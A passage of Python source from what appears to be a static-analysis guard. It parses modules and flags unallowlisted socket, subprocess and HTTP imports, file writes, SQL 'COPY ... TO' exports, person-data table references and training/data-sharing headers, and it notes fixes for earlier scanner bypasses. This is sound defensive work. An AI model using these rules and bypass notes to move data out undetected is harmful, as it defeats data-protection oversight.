                return _resolve_str_values(fn.value, env, depth=depth + 1)
            if fn.attr in ("lower", "upper", "strip", "lstrip", "rstrip"):
                bvals, bdyn = _resolve_str_values(fn.value, env, depth=depth + 1)
                return {getattr(v, fn.attr)() for v in bvals}, bdyn
            if fn.attr == "replace" and len(node.args) == 2:
                bvals, bdyn = _resolve_str_values(fn.value, env, depth=depth + 1)
                ovals, odyn = _resolve_str_values(node.args[0], env, depth=depth + 1)
                nvals, ndyn = _resolve_str_values(node.args[1], env, depth=depth + 1)
                if bvals and ovals and nvals:
                    return (
                        {b.replace(o, n) for b in bvals for o in ovals for n in nvals},
                        (bdyn or odyn or ndyn),
                    )
                return set(), True
            if fn.attr == "join" and len(node.args) == 1:
                sep_vals, sep_dyn = _resolve_str_values(fn.value, env, depth=depth + 1)
                arg = node.args[0]
                if not sep_vals:
                    return set(), True
                # "".join(reversed("..."))
                if (
                    isinstance(arg, ast.Call)
                    and isinstance(arg.func, ast.Name)
                    and arg.func.id == "reversed"
                    and len(arg.args) == 1
                ):
                    rvals, rdyn = _resolve_str_values(arg.args[0], env, depth=depth + 1)
                    return {s.join(reversed(r)) for s in sep_vals for r in rvals}, (sep_dyn or rdyn or not rvals)
                # "".join(["a", "b"])
                if isinstance(arg, (ast.List, ast.Tuple)):
                    parts_sets: list[set[str]] = []
                    any_dyn = sep_dyn
                    for elt in arg.elts:
                        ev, ed = _resolve_str_values(elt, env, depth=depth + 1)
                        if ed or not ev:
                            any_dyn = True
                            return set(), True
                        parts_sets.append(ev)
                    joined_vals = {""}
                    for idx_p, ps in enumerate(parts_sets):
                        if idx_p == 0:
                            joined_vals = set(ps)
                        else:
                            joined_vals = {
                                a + sep + b
                                for a in list(joined_vals)[:8]
                                for sep in sep_vals
                                for b in list(ps)[:8]
                            }
                    return joined_vals, any_dyn
                return set(), True
            if fn.attr == "format":
                bvals, bdyn = _resolve_str_values(fn.value, env, depth=depth + 1)
                pos_vals = [_resolve_str_values(a, env, depth=depth + 1) for a in node.args]
                kw_vals = {
                    kw.arg: _resolve_str_values(kw.value, env, depth=depth + 1)
                    for kw in node.keywords
                    if kw.arg
                }
                if (
                    bvals
                    and all(v and not d for v, d in pos_vals)
                    and all(v and not d for v, d in kw_vals.values())
                ):
                    out = set()
                    p0 = [next(iter(v)) for v, _ in pos_vals]
                    k0 = {k: next(iter(v)) for k, (v, _) in kw_vals.items()}
                    for b in bvals:
                        try:
                            out.add(b.format(*p0, **k0))
                        except Exception:
                            pass
                    return out, (bdyn or not out)
                return set(), True

    return set(), True


def _resolve_seq_of_strings(
    node: ast.AST,
    env: dict[str, set[str]],
    seq_env: dict[str, list[set[str]]],
) -> list[set[str]] | None:
    if isinstance(node, ast.Name) and node.id in seq_env:
        return seq_env[node.id]
    if isinstance(node, (ast.List, ast.Tuple, ast.Set)):
        items: list[set[str]] = []
        for elt in node.elts:
            vals, _ = _resolve_str_values(elt, env)
            items.append(vals)
        return items
    return None


def _build_scope_envs(
    body: list[ast.stmt],
    parent_str_env: dict[str, set[str]] | None = None,
    parent_seq_env: dict[str, list[set[str]]] | None = None,
    parent_alias_env: dict[str, str] | None = None,
) -> tuple[dict[str, set[str]], dict[str, list[set[str]]], dict[str, str]]:
    """Collect string constants, string sequences, and callable/module aliases in a scope.

    Walks Assign, AnnAssign, NamedExpr, and MatchAs!
    """
    str_env: dict[str, set[str]] = {k: set(v) for k, v in (parent_str_env or {}).items()}
    seq_env: dict[str, list[set[str]]] = dict(parent_seq_env or {})
    alias_env: dict[str, str] = dict(parent_alias_env or {})

    def _alias_of(expr: ast.AST) -> str | None:
        if isinstance(expr, ast.Name):
            return alias_env.get(expr.id, expr.id)
        if isinstance(expr, ast.Attribute):
            # e.g. Path("out.dat").write_text -> "<Path>.write_text"
            if (
                isinstance(expr.value, ast.Call)
                and isinstance(expr.value.func, (ast.Name, ast.Attribute))
            ):
                base = _alias_of(expr.value.func)
                if base in ("Path", "pathlib.Path", "PosixPath", "WindowsPath"):
                    return f"<PathInstance>.{expr.attr}"
            base = _alias_of(expr.value)
            if base:
                return f"{base}.{expr.attr}"
        return None

    def _record_binding(name: str, value: ast.AST | None) -> None:
        if value is None:
            return
        vals, _ = _resolve_str_values(value, str_env)
        if vals:
            str_env.setdefault(name, set()).update(vals)
        seq = _resolve_seq_of_strings(value, str_env, seq_env)
        if seq is not None:
            seq_env[name] = seq
        al = _alias_of(value)
        if al:
            alias_env[name] = al

    # Seed from imports and assignments (2 passes so simple forward/chained defs settle).
    for _pass in range(2):
        for node in ast.walk(ast.Module(body=body, type_ignores=[])):
            if isinstance(node, ast.Import):
                for a in node.names:
                    local = a.asname or a.name.split(".")[0]
                    alias_env[local] = a.name
            elif isinstance(node, ast.ImportFrom):
                mod = node.module or ""
                for a in node.names:
                    if a.name == "*":
                        continue
                    local = a.asname or a.name
                    alias_env[local] = f"{mod}.{a.name}" if mod else a.name
            elif isinstance(node, ast.Assign):
                for tgt in node.targets:
                    if isinstance(tgt, ast.Name):
                        _record_binding(tgt.id, node.value)
            elif isinstance(node, ast.AnnAssign) and isinstance(node.target, ast.Name):
                _record_binding(node.target.id, node.value)
            elif isinstance(node, ast.NamedExpr) and isinstance(node.target, ast.Name):
                _record_binding(node.target.id, node.value)
            elif isinstance(node, ast.Match):
                # Propagate match subject to ast.MatchAs patterns (`match x: case y:`)
                for case in node.cases:
                    for sub in ast.walk(case.pattern):
                        if isinstance(sub, ast.MatchAs) and sub.name:
                            _record_binding(sub.name, node.subject)

    return str_env, seq_env, alias_env


def _resolve_import_module(rel_posix: str, node: ast.ImportFrom) -> str:
    """Resolve relative or absolute ImportFrom module name to a dotted string."""
    if node.level == 0:
        return node.module or ""
    parts = pathlib.PurePosixPath(rel_posix).with_suffix("").parts
    if parts and parts[-1] == "__init__":
        parts = parts[:-1]
    base = parts[:-node.level] if node.level <= len(parts) else ()
    if node.module:
        return ".".join((*base, node.module))
    return ".".join(base)


def _is_truthy_ast_value(node: ast.AST | None) -> bool:
    """Fail-closed truthiness check for training/sharing flags (False/None/0 are safe)."""
    if node is None:
        return False
    if isinstance(node, ast.Constant):
        return bool(node.value)
    # Any non-constant expression for a training flag fails closed!
    return True


def _check_training_key_value(
    rel_posix: str,
    lineno: int,
    key_vals: set[str],
    val_node: ast.AST | None,
    findings: list[str],
    *,
    always_forbid_key: bool = False,
) -> None:
    for k in key_vals:
        kl = k.strip().lower()
        if kl in FORBIDDEN_TRAINING_HEADERS:
            findings.append(
                f"{rel_posix}:L{lineno}: forbidden training/data-sharing header {k!r}"
            )
        elif kl in FORBIDDEN_TRAINING_KEYS:
            if always_forbid_key or _is_truthy_ast_value(val_node):
                findings.append(
                    f"{rel_posix}:L{lineno}: forbidden training/data-sharing field/key {k!r}"
                )


def _is_read_only_mode(mode_node: ast.AST | None, str_env: dict[str, set[str]]) -> bool:
    """Return True ONLY when open/Path.open mode is provably read-only."""
    if mode_node is None:
        return True  # default mode of open() / Path.open() is 'r'
    vals, is_dyn = _resolve_str_values(mode_node, str_env)
    if is_dyn or not vals:
        return False  # fail closed on dynamic/unknown mode!
    return all(
        m in ("r", "rb", "rt", "rU", "U")
        and not any(c in m for c in ("w", "a", "x", "+"))
        for m in vals
    )


def _classify_file_write_call(
    call: ast.Call,
    str_env: dict[str, set[str]],
    alias_env: dict[str, str],
    expr_env: dict[str, ast.AST] | None = None,
) -> tuple[bool, ast.AST | None, str]:
    """Detect direct, aliased, bound, and unbound file-write calls.

    Returns `(is_write, path_arg_node, kind_label)`.
    """
    fn = call.func
    # Resolve effective target name via alias_env
    resolved: str | None = None
    is_bound_method = False
    if isinstance(fn, ast.Name):
        resolved = alias_env.get(fn.id, fn.id)
    elif isinstance(fn, ast.Attribute):
        if isinstance(fn.value, ast.Name):
            base = alias_env.get(fn.value.id, fn.value.id)
            resolved = f"{base}.{fn.attr}"
            # If base is NOT a class/module (e.g., `path.open(...)`), it's a bound method
            if base not in ("pathlib.Path", "Path", "PosixPath", "WindowsPath", "os", "posix", "io", "codecs", "shutil", "tempfile", "json", "csv", "packages.spine.proof.export"):
                is_bound_method = True
        elif (
            isinstance(fn.value, ast.Call)
            and isinstance(fn.value.func, (ast.Name, ast.Attribute))
        ):
            resolved = f"<instance>.{fn.attr}"
            is_bound_method = True
        elif isinstance(fn.value, ast.BinOp) and isinstance(fn.value.op, ast.Div):
            # e.g. `(outdir / "file.txt").write_text(...)`
            resolved = f"<PathExpr>.{fn.attr}"
            is_bound_method = True
        elif isinstance(fn.value, ast.Attribute):
            # e.g. `pathlib.Path.open(p, 'w')` or `packages.spine.proof.export.write_export(...)`
            parts: list[str] = [fn.attr]
            cur: ast.AST = fn.value
            while isinstance(cur, ast.Attribute):
                parts.append(cur.attr)
                cur = cur.value
            if isinstance(cur, ast.Name):
                parts.append(alias_env.get(cur.id, cur.id))
                resolved = ".".join(reversed(parts))

    if not resolved:
        return False, None, ""

    # 1. open(...) / io.open(...) / codecs.open(...) (direct or aliased `w = open`)
    if resolved in ("open", "builtins.open", "io.open", "codecs.open"):
        mode_node = None
        if len(call.args) >= 2:
            mode_node = call.args[1]
        for kw in call.keywords:
            if kw.arg == "mode":
                mode_node = kw.value
        if not _is_read_only_mode(mode_node, str_env):
            path_arg = call.args[0] if call.args else next(
                (kw.value for kw in call.keywords if kw.arg == "file"), None
            )
            return True, path_arg, resolved
        return False, None, ""

    # 2. Unbound Path.open(self_path, mode='w') vs bound path.open(mode='w')!
    if resolved in (
        "Path.open", "pathlib.Path.open", "PosixPath.open", "WindowsPath.open",
    ):
        # Unbound: arg 0 is self (the Path!), arg 1 is mode!
        mode_node = call.args[1] if len(call.args) >= 2 else None
        for kw in call.keywords:
            if kw.arg == "mode":
                mode_node = kw.value
        if not _is_read_only_mode(mode_node, str_env):
            path_arg = call.args[0] if call.args else None
            return True, path_arg, f"unbound {resolved}"
        return False, None, ""

    if (resolved.endswith(".open") and is_bound_method) or resolved == "<PathInstance>.open":
        # Ignore known non-file `.open` objects like `_OPENER.open(req)`
        if isinstance(fn, ast.Attribute) and isinstance(fn.value, ast.Name) and fn.value.id == "_OPENER":
            return False, None, ""
        mode_node = call.args[0] if len(call.args) >= 1 else None
        for kw in call.keywords:
            if kw.arg == "mode":
                mode_node = kw.value
        if not _is_read_only_mode(mode_node, str_env):
            path_arg = fn.value if isinstance(fn, ast.Attribute) else None
            return True, path_arg, resolved
        return False, None, ""

    # 3. Path.write_text / Path.write_bytes (bound, unbound, or aliased `wt = Path(...).write_text`)
    if (
        resolved.endswith(".write_text")
        or resolved.endswith(".write_bytes")
        or resolved in ("write_text", "write_bytes")
    ):
        path_arg = (
            fn.value if (isinstance(fn, ast.Attribute) and is_bound_method)
            else (call.args[0] if call.args else None)
        )
        return True, path_arg, resolved

    # 4. write_export (direct, aliased, or qualified `packages.spine.proof.export.write_export`)
    if resolved == "write_export" or resolved.endswith(".write_export"):
        path_arg = call.args[0] if call.args else None
        return True, path_arg, "write_export"

    # 5. os.write / os.fdopen (non-readonly) / os.open (with write flags) — handles `o = os`!
    if resolved in ("os.write", "posix.write"):
        return True, None, resolved
    if resolved in ("os.fdopen", "posix.fdopen"):
        mode_node = call.args[1] if len(call.args) >= 2 else None
        for kw in call.keywords:
            if kw.arg == "mode":
                mode_node = kw.value
        if not _is_read_only_mode(mode_node, str_env):
            return True, None, resolved
        return False, None, ""
    if resolved in ("os.open", "posix.open"):
        flags_node = call.args[1] if len(call.args) >= 2 else None
        if isinstance(flags_node, ast.Name) and expr_env and flags_node.id in expr_env:
            flags_node = expr_env[flags_node.id]
        flags_src = ast.unparse(flags_node) if flags_node is not None else ""
        if any(tok in flags_src for tok in ("O_WRONLY", "O_RDWR", "O_CREAT", "O_APPEND", "O_TRUNC")):
            return True, (call.args[0] if call.args else None), resolved
        # Non-literal/unknown flags fail closed if O_RDONLY isn't the sole access mode
        if "O_RDONLY" not in flags_src:
            return True, (call.args[0] if call.args else None), resolved
        return False, None, ""

    # 6. tempfile.NamedTemporaryFile(..., delete=False) / mkstemp
    if resolved in ("tempfile.NamedTemporaryFile", "NamedTemporaryFile"):
        for kw in call.keywords:
            if kw.arg == "delete" and not _is_truthy_ast_value(kw.value):
                return True, None, "NamedTemporaryFile(delete=False)"
        return False, None, ""
    if resolved in ("tempfile.mkstemp", "mkstemp"):
        return True, None, resolved

    return False, None, ""


def _all_bound_names_in_node(node: ast.AST) -> set[str]:
    """Return EVERY variable name bound inside `node`, including ast.MatchAs / MatchStar / MatchMapping."""
    names: set[str] = set()
    for sub in ast.walk(node):
        if isinstance(sub, ast.Name) and isinstance(sub.ctx, ast.Store):
            names.add(sub.id)
        elif isinstance(sub, ast.MatchAs) and sub.name:
            names.add(sub.name)
        elif isinstance(sub, ast.MatchStar) and sub.name:
            names.add(sub.name)
        elif isinstance(sub, ast.MatchMapping) and sub.rest:
            names.add(sub.rest)
        elif isinstance(sub, ast.ExceptHandler) and sub.name:
            names.add(sub.name)
    return names


def _is_audited_ephemeral_tempdir_write(
    rel_posix: str,
    func_node: ast.FunctionDef | ast.AsyncFunctionDef | None,
    write_call: ast.Call,
    path_arg: ast.AST | None,
) -> bool:
    """Strictly verify a file write lives inside a zero-arg `with tempfile.TemporaryDirectory() as d:`.

    Closes BOTH Round-3 bypasses on `_is_audited_worker_ca_pin_write`:
      1. `tempfile.TemporaryDirectory(dir=..., delete=False)` — REFUSED because
         `TemporaryDirectory()` MUST take ZERO positional and ZERO keyword args!
      2. `match target_path: case pinned:` — REFUSED because ANY rebinding of
         the path variable or tempdir variable (including `ast.MatchAs`,
         `ast.MatchStar`, `ast.MatchMapping`, `ast.Assign`, `ast.AnnAssign`,
         `ast.NamedExpr`, `ast.For`, `ast.With`) disqualifies the carveout!
    """
    if func_node is None:
        return False
    allowed_funcs = ALLOWED_EPHEMERAL_TEMPDIR_WRITE_FUNCS.get(rel_posix, frozenset())
    if func_node.name not in allowed_funcs:
        return False
    if not isinstance(path_arg, ast.Name):
        return False
    target_var = path_arg.id

    # Walk parent `ast.With` blocks inside func_node that contain `write_call`.
    for node in ast.walk(func_node):
        if not isinstance(node, ast.With):
            continue
        if not any(sub is write_call for sub in ast.walk(node)):
            continue
        for item in node.items:
            ctx = item.context_expr
            if not (
                isinstance(ctx, ast.Call)
                and (
                    (
                        isinstance(ctx.func, ast.Attribute)
                        and isinstance(ctx.func.value, ast.Name)
                        and ctx.func.value.id == "tempfile"
                        and ctx.func.attr == "TemporaryDirectory"
                    )
                    or (isinstance(ctx.func, ast.Name) and ctx.func.id == "TemporaryDirectory")
                )
            ):
                continue
            # STRICT: zero positional args AND zero keyword args (blocks dir=... and delete=False!).
            if ctx.args or ctx.keywords:
                continue
            if not isinstance(item.optional_vars, ast.Name):
                continue
            dir_var = item.optional_vars.id

            # Verify `dir_var` is NEVER rebound inside the `with` body (including MatchAs!).
            body_mod = ast.Module(body=node.body, type_ignores=[])
            if dir_var in _all_bound_names_in_node(body_mod):
                continue

            def _is_safe_temp_join(var_name: str, *, require_before_lineno: int | None = None) -> bool:
                bindings: list[tuple[int, ast.AST, bool]] = []
                top_body_ids = {id(st) for st in node.body}
                for sub in ast.walk(body_mod):
                    if isinstance(sub, ast.Assign):
                        for t in sub.targets:
                            if isinstance(t, ast.Name) and t.id == var_name:
                                bindings.append((sub.lineno, sub.value, id(sub) in top_body_ids))
                            elif isinstance(t, (ast.Tuple, ast.List)):
                                if var_name in _all_bound_names_in_node(t):
                                    return False
                    elif isinstance(sub, ast.AnnAssign) and isinstance(sub.target, ast.Name) and sub.target.id == var_name:
                        return False
                    elif isinstance(sub, ast.NamedExpr) and isinstance(sub.target, ast.Name) and sub.target.id == var_name:
                        return False
                    elif isinstance(sub, ast.MatchAs) and sub.name == var_name:
                        return False
                    elif isinstance(sub, ast.MatchStar) and sub.name == var_name:
                        return False
                    elif isinstance(sub, ast.MatchMapping) and sub.rest == var_name:
                        return False
                    elif isinstance(sub, ast.For) and var_name in _all_bound_names_in_node(sub.target):
                        return False
                    elif isinstance(sub, ast.With) and any(
                        wi.optional_vars is not None and var_name in _all_bound_names_in_node(wi.optional_vars)
                        for wi in sub.items
                    ):
                        return False
                if len(bindings) != 1:
                    return False
                bind_lineno, rhs, is_top_level = bindings[0]
                if not is_top_level:
                    return False
                if require_before_lineno is not None and bind_lineno >= require_before_lineno:
                    return False
                return bool(
                    isinstance(rhs, ast.Call)
                    and isinstance(rhs.func, ast.Attribute)
                    and rhs.func.attr == "join"
                    and isinstance(rhs.func.value, ast.Attribute)
                    and rhs.func.value.attr == "path"
                    and isinstance(rhs.func.value.value, ast.Name)
                    and rhs.func.value.value.id == "os"
                    and len(rhs.args) == 2
                    and not rhs.keywords
                    and isinstance(rhs.args[0], ast.Name)
                    and rhs.args[0].id == dir_var
                    and isinstance(rhs.args[1], ast.Constant)
                    and isinstance(rhs.args[1].value, str)
                    and "/" not in rhs.args[1].value
                    and "\\" not in rhs.args[1].value
                    and rhs.args[1].value not in ("", ".", "..")
                )

            if _is_safe_temp_join(target_var, require_before_lineno=write_call.lineno):
                return True

            # Also verify `for path, raw in ((qpath, ...), (rpath, ...), ...):` where
            # every iterated path variable satisfies `_is_safe_temp_join` and `target_var`
            # is NEVER rebound outside that single `for` target!
            if rel_posix == "packages/spine/store/anchor.py":
                for sub in ast.walk(body_mod):
                    if (
                        isinstance(sub, ast.For)
                        and any(x is write_call for x in ast.walk(sub))
                        and isinstance(sub.target, ast.Tuple)
                        and len(sub.target.elts) == 2
                        and isinstance(sub.target.elts[0], ast.Name)
                        and sub.target.elts[0].id == target_var
                        and isinstance(sub.iter, (ast.Tuple, ast.List))
                        and sub.iter.elts
                        and all(
                            isinstance(pair, ast.Tuple)
                            and len(pair.elts) == 2
                            and isinstance(pair.elts[0], ast.Name)
                            and _is_safe_temp_join(pair.elts[0].id)
                            for pair in sub.iter.elts
                        )
                    ):
                        # Ensure target_var is not rebound inside the loop body (incl. MatchAs!)
                        loop_body = ast.Module(body=sub.body, type_ignores=[])
                        if target_var not in _all_bound_names_in_node(loop_body):
                            return True
    return False


def scan_python_source(
    source_text: str,
    rel_posix: str,
    *,
    tree_kind: str = "packages",
    forbid_test_imports: bool = True,
) -> list[str]:
    """Scan a single shipped Python module under closed positive allowlists."""
    findings: list[str] = []
    try:
        tree = ast.parse(source_text, filename=rel_posix)
    except SyntaxError as exc:
        return [f"{rel_posix}: syntax error ({exc})"]

    doc_ids = _strip_docstrings_nodes(tree)
    allowed_top = (
        ALLOWED_PACKAGES_TOP_IMPORTS
        if tree_kind == "packages"
        else ALLOWED_EVALS_TOP_IMPORTS
    )

    # Track all imported module aliases (so `s = sys; getattr(s, ...)` is caught!)
    module_alias_names: set[str] = set()

    # ── Pass A: Closed Positive Import Audit (both ast.Import & ast.ImportFrom) ──
    for node in ast.walk(tree):
        if isinstance(node, ast.Import):
            for alias in node.names:
                mod = alias.name
                top = mod.split(".")[0]
                local = alias.asname or top
                module_alias_names.add(local)
                if top not in allowed_top:
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: unallowlisted import {mod!r}"
                    )
                if forbid_test_imports and "tests" in mod.split("."):
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: forbidden test import {mod!r}"
                    )
                if top == "socket" and rel_posix not in ALLOWED_SOCKET_IMPORTERS:
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: unallowlisted socket import"
                    )
                if (mod == "http.client" or mod.startswith("http.client.")) and rel_posix not in ALLOWED_HTTP_CLIENT_IMPORTERS:
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: unallowlisted http.client import"
                    )
                if (mod == "urllib.request" or mod.startswith("urllib.request.")) and rel_posix not in ALLOWED_URLLIB_REQUEST_IMPORTERS:
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: unallowlisted urllib.request import"
                    )
                if top == "subprocess" and rel_posix not in ALLOWED_SUBPROCESS_IMPORTERS:
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: unallowlisted subprocess import"
                    )
                if top == "importlib" and rel_posix not in ALLOWED_IMPORTLIB_IMPORTERS:
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: unallowlisted importlib import"
                    )
                if mod == "packages.spine.understand.client" or mod.startswith("packages.spine.understand.client."):
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: forbidden whole-module import of {mod!r}"
                    )
                if mod == "packages.spine.understand.provider" or mod.startswith("packages.spine.understand.provider."):
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: forbidden whole-module import of {mod!r}"
                    )
                if mod == "packages.spine.notify.wire_transport" and rel_posix not in ALLOWED_WIRE_TRANSPORT_IMPORTERS:
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: unallowlisted wire_transport import"
                    )
                if mod == "packages.spine.api.oidc" and rel_posix not in ALLOWED_OIDC_IMPORTERS:
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: unallowlisted oidc import"
                    )
                if mod == "packages.spine.proof.tsa" and rel_posix not in ALLOWED_TSA_IMPORTERS:
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: unallowlisted proof.tsa import"
                    )
                if mod == "packages.spine.proof.export" and rel_posix not in ALLOWED_WRITE_EXPORT_IMPORTERS:
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: unallowlisted whole-module proof.export import"
                    )

        elif isinstance(node, ast.ImportFrom):
            mod = _resolve_import_module(rel_posix, node)
            top = mod.split(".")[0] if mod else ""
            names = [a.name for a in node.names]
            if top and top not in allowed_top:
                findings.append(
                    f"{rel_posix}:L{node.lineno}: unallowlisted from-import {mod!r}"
                )
            if forbid_test_imports:
                mod_parts = mod.split(".") if mod else []
                for nm in names:
                    if "tests" in mod_parts or nm == "tests":
                        if (rel_posix, mod, nm) not in ALLOWED_EVAL_TEST_IMPORTS:
                            findings.append(
                                f"{rel_posix}:L{node.lineno}: forbidden test import from {mod!r} import {nm!r}"
                            )
            if top == "socket" and rel_posix not in ALLOWED_SOCKET_IMPORTERS:
                findings.append(f"{rel_posix}:L{node.lineno}: unallowlisted socket import")
            if (mod == "http.client" or (mod == "http" and "client" in names)) and rel_posix not in ALLOWED_HTTP_CLIENT_IMPORTERS:
                findings.append(f"{rel_posix}:L{node.lineno}: unallowlisted http.client import")
            if (mod == "urllib.request" or (mod == "urllib" and "request" in names)):
                if rel_posix not in ALLOWED_URLLIB_REQUEST_IMPORTERS:
                    findings.append(f"{rel_posix}:L{node.lineno}: unallowlisted urllib.request import")
                elif rel_posix == "packages/spine/api/app.py" and any(n != "parse_http_list" for n in names):
                    findings.append(f"{rel_posix}:L{node.lineno}: api/app.py may only import parse_http_list from urllib.request")
            if top == "subprocess" and rel_posix not in ALLOWED_SUBPROCESS_IMPORTERS:
                findings.append(f"{rel_posix}:L{node.lineno}: unallowlisted subprocess import")
            if top == "importlib" and rel_posix not in ALLOWED_IMPORTLIB_IMPORTERS:
                findings.append(f"{rel_posix}:L{node.lineno}: unallowlisted importlib import")

            # Gate understand.client & understand.provider (both `from ...client import x` and `from ...understand import client`)
            if mod == "packages.spine.understand.client":
                allowed_syms = ALLOWED_UNDERSTAND_CLIENT_IMPORTERS.get(rel_posix, frozenset())
                for nm in names:
                    if nm == "*" or nm not in allowed_syms:
                        findings.append(
                            f"{rel_posix}:L{node.lineno}: unallowlisted understand.client symbol {nm!r}"
                        )
            elif mod == "packages.spine.understand" and "client" in names:
                if rel_posix not in ALLOWED_EVAL_CLIENT_MODULE_IMPORTERS:
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: forbidden module import `from packages.spine.understand import client`"
                    )
                else:
                    for a in node.names:
                        if a.name == "client":
                            module_alias_names.add(a.asname or a.name)

            if mod == "packages.spine.understand.provider" or (
                mod == "packages.spine.understand" and "provider" in names
            ):
                allowed_syms = ALLOWED_UNDERSTAND_PROVIDER_IMPORTERS.get(rel_posix, frozenset())
                if mod == "packages.spine.understand":
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: forbidden module import `from packages.spine.understand import provider`"
                    )
                else:
                    for nm in names:
                        if nm == "*" or nm not in allowed_syms:
                            findings.append(
                                f"{rel_posix}:L{node.lineno}: unallowlisted understand.provider symbol {nm!r}"
                            )

            if (
                mod == "packages.spine.notify.wire_transport"
                or (mod == "packages.spine.notify" and "wire_transport" in names)
            ) and rel_posix not in ALLOWED_WIRE_TRANSPORT_IMPORTERS:
                findings.append(
                    f"{rel_posix}:L{node.lineno}: unallowlisted wire_transport import"
                )
            if (
                mod == "packages.spine.api.oidc"
                or (mod == "packages.spine.api" and "oidc" in names)
            ) and rel_posix not in ALLOWED_OIDC_IMPORTERS:
                findings.append(
                    f"{rel_posix}:L{node.lineno}: unallowlisted oidc import"
                )
            if (
                mod == "packages.spine.proof.tsa"
                or (mod == "packages.spine.proof" and "tsa" in names)
            ) and rel_posix not in ALLOWED_TSA_IMPORTERS:
                findings.append(
                    f"{rel_posix}:L{node.lineno}: unallowlisted proof.tsa import"
                )
            if mod == "packages.spine.proof.export":
                if ("write_export" in names or "*" in names) and rel_posix not in ALLOWED_WRITE_EXPORT_IMPORTERS:
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: unallowlisted write_export import"
                    )
            elif mod == "packages.spine.proof" and "export" in names:
                if rel_posix not in ALLOWED_WRITE_EXPORT_IMPORTERS:
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: unallowlisted proof.export module import"
                    )

    # ── Pass B: Module-level & Per-function Unified Resolution + Reflection + Payload + Invariant D ──
    mod_str_env, mod_seq_env, mod_alias_env = _build_scope_envs(tree.body)
    # Propagate aliases of imported modules (e.g. `s = sys` -> `s` is a module alias!)
    for var_name, target in mod_alias_env.items():
        if target in module_alias_names or target.split(".")[0] in module_alias_names:
            module_alias_names.add(var_name)

    # Unified Pass-1: detect ALL referenced PERSON_DATA_TABLES across the entire module
    # using the EXACT SAME `_resolve_str_values` resolver as Pass 2!
    person_tables_referenced: set[str] = set()

    def _scan_scope(
        stmts: list[ast.stmt],
        func_node: ast.FunctionDef | ast.AsyncFunctionDef | None,
        parent_str_env: dict[str, set[str]],
        parent_seq_env: dict[str, list[set[str]]],
        parent_alias_env: dict[str, str],
        scope_mod_aliases: set[str],
    ) -> list[tuple[ast.Call, ast.AST | None, str, ast.FunctionDef | ast.AsyncFunctionDef | None]]:
        str_env, seq_env, alias_env = _build_scope_envs(
            stmts, parent_str_env, parent_seq_env, parent_alias_env
        )
        # Track single-assignment local expressions (e.g., `flags = os.O_RDONLY | ...`)
        expr_env: dict[str, ast.AST] = {}
        expr_counts: dict[str, int] = {}
        for s_node in ast.walk(ast.Module(body=stmts, type_ignores=[])):
            if isinstance(s_node, ast.Assign):
                for t in s_node.targets:
                    if isinstance(t, ast.Name):
                        expr_counts[t.id] = expr_counts.get(t.id, 0) + 1
                        expr_env[t.id] = s_node.value
        for k, cnt in expr_counts.items():
            if cnt > 1:
                expr_env.pop(k, None)

        local_mod_aliases = set(scope_mod_aliases)
        for var_name, target in alias_env.items():
            if target in local_mod_aliases or target.split(".")[0] in local_mod_aliases:
                local_mod_aliases.add(var_name)

        writes_found: list[tuple[ast.Call, ast.AST | None, str, ast.FunctionDef | ast.AsyncFunctionDef | None]] = []

        # Collect nodes belonging directly to this scope (not descending into nested defs,
        # which get their own recursive `_scan_scope` with full local env!).
        def _walk_own(node: ast.AST) -> None:
            if id(node) in doc_ids:
                return

            # Recurse into nested functions with inherited envs
            if isinstance(node, (ast.FunctionDef, ast.AsyncFunctionDef)) and node is not func_node:
                writes_found.extend(
                    _scan_scope(
                        node.body, node, str_env, seq_env, alias_env, local_mod_aliases
                    )
                )
                return

            # 1. Check Pydantic BaseModel / class field definitions for training flags
            if isinstance(node, ast.ClassDef):
                for cls_stmt in node.body:
                    if isinstance(cls_stmt, ast.AnnAssign) and isinstance(cls_stmt.target, ast.Name):
                        _check_training_key_value(
                            rel_posix, cls_stmt.lineno, {cls_stmt.target.id}, cls_stmt.value, findings
                        )
                    elif isinstance(cls_stmt, ast.Assign):
                        for tgt in cls_stmt.targets:
                            if isinstance(tgt, ast.Name):
                                _check_training_key_value(
                                    rel_posix, cls_stmt.lineno, {tgt.id}, cls_stmt.value, findings
                                )

            # 2. Check string / TemplateStr / JoinedStr / sliced / decoded values for:
            #    - PERSON_DATA_TABLES (unified Pass 1!)
            #    - SQL COPY ... TO
            #    - Forbidden training paths & headers
            if isinstance(node, (ast.Constant, ast.JoinedStr, ast.Subscript, ast.BinOp, ast.Call)) or (
                _AST_TEMPLATE_STR is not None and isinstance(node, _AST_TEMPLATE_STR)
            ):
                vals, _ = _resolve_str_values(node, str_env)
                for s in vals:
                    for tm in _PERSON_TABLE_RE.finditer(s):
                        person_tables_referenced.add(tm.group(0).lower())
                    if tree_kind == "packages" and _SQL_COPY_TO_RE.search(s):
                        findings.append(
                            f"{rel_posix}:L{getattr(node, 'lineno', 0)}: forbidden SQL COPY ... TO statement"
                        )
                    if _FORBIDDEN_TRAINING_PATH_RE.search(s) and "/" in s and " " not in s.strip():
                        findings.append(
                            f"{rel_posix}:L{getattr(node, 'lineno', 0)}: forbidden training/upload endpoint path {s!r}"
                        )
                    if s.strip().lower() in FORBIDDEN_TRAINING_HEADERS:
                        findings.append(
                            f"{rel_posix}:L{getattr(node, 'lineno', 0)}: forbidden training/sharing header {s!r}"
                        )

            # 3. Check dict literals, DictComp, dict(...), dict(zip(...)), dict.fromkeys(...)
            if isinstance(node, ast.Dict):
                for k_node, v_node in zip(node.keys, node.values):
                    if k_node is None:
                        continue
                    kvals, _ = _resolve_str_values(k_node, str_env)
                    _check_training_key_value(rel_posix, node.lineno, kvals, v_node, findings)
            elif isinstance(node, ast.DictComp):
                kvals, _ = _resolve_str_values(node.key, str_env)
